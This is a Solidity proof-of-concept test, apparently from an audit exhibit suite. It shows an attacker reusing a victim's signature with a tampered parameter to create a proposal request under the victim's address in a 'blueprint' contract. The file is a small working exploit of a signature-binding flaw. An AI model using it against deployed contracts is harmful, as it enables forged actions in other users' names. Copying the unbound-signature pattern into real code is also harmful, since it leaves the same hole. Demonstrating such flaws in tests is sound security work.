// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_232_L11_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        uint256 pk = 0xA11CE;
        address victim = vm.addr(pk);
        address attacker = address(0xBAD);
        _victim(victim);
        _attacker(attacker);

        bytes32 pid = keccak256("proposal-project-1");
        string memory origParam = "origParam";
        string memory origURL = "https://app.crestal.network";

        bytes32 digest = blueprint.getRequestProposalDigest(pid, origParam, origURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        // Attacker substitutes base64RecParam with a tampered value
        string memory tamperedParam = "tampered";
        vm.prank(attacker);
        bytes32 reqID = blueprint.createProjectIDAndProposalRequestWithSig(pid, tamperedParam, origURL, sig);

        // If fields are bound into the digest, the recovered signer is not the victim,
        // so the victim's latestProposalRequestID remains unchanged and this assertion fails.
        assertEq(
            blueprint.getLatestProposalRequestID(victim),
            reqID,
            "signature did not bind base64RecParam"
        );
    }
}
